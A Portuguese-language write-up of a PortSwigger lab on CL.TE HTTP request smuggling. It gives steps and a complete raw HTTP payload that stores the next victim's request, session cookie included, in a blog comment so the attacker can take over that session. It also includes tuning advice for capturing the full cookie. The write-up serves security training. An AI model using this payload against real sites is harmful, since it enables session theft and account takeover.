# Lab 09 — Exploiting HTTP request smuggling to capture other users' requests

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests  
**Categoria:** HTTP Request Smuggling

## Objetivo
Capturar a requisição HTTP completa de outro usuário (incluindo seu cookie de sessão) armazenando-a em um comentário de blog, e usar o cookie roubado para autenticar como essa vítima.

## Vulnerabilidade
**CL.TE com captura de requisições**: Smugglando um POST para o endpoint de comentários com `Content-Length` inflado, o back-end aguarda mais bytes que chegam da próxima requisição real da vítima. Esses bytes (incluindo headers com cookies) são armazenados no campo `comment`, ficando visíveis no blog.

## Configuração do Burp Suite
- "Update Content-Length" habilitado para a requisição externa
- Protocolo: HTTP/1
- O parâmetro `comment=` deve ser o **último** no corpo do POST smugglado

## Passos para resolver
1. Faça um comentário normal no blog e intercepte o POST para ver os parâmetros e CSRF token
2. Anote o seu `session` cookie e `csrf` token
3. Monte o payload com `comment=` como último parâmetro e `Content-Length: 400` inflado
4. Envie o payload repetidamente (a cada ~30 segundos)
5. Navegue até o post de comentários (`/post?postId=5`)
6. Um dos comentários conterá a requisição HTTP da vítima com o `Cookie: session=...`
7. Copie o cookie de sessão da vítima e substitua o seu no navegador
8. Acesse `/my-account` como a vítima para completar o lab

## Payload HTTP Raw
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 256
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=SUA-SESSAO

csrf=SEU-CSRF-TOKEN&postId=5&name=Atacante&email=atacante@evil.com&website=&comment=
```

## Por que funciona
1. **Requisição externa (CL.TE):** Front-end encaminha os 256 bytes. Back-end processa chunk `0` e deixa o `POST /post/comment...` no socket
2. **Content-Length: 400 inflado:** O corpo do POST smugglado (`csrf=...&comment=`) tem menos de 400 bytes. O back-end aguarda os bytes restantes
3. **Próxima requisição da vítima:** os bytes iniciais da requisição da vítima (incluindo `GET / HTTP/1.1\r\nHost: ...\r\nCookie: session=VITIMA\r\n...`) preenchem os bytes esperados
4. O back-end armazena no banco de dados: `comment = [payload inicial] + [início da requisição da vítima]`
5. O comentário aparece no blog com os headers da vítima, incluindo o cookie de sessão

**Ajuste fino:** Se o cookie aparecer truncado, aumente gradualmente o `Content-Length` (500, 600, 700...) até capturar o cookie completo. Valores muito altos podem causar timeout.
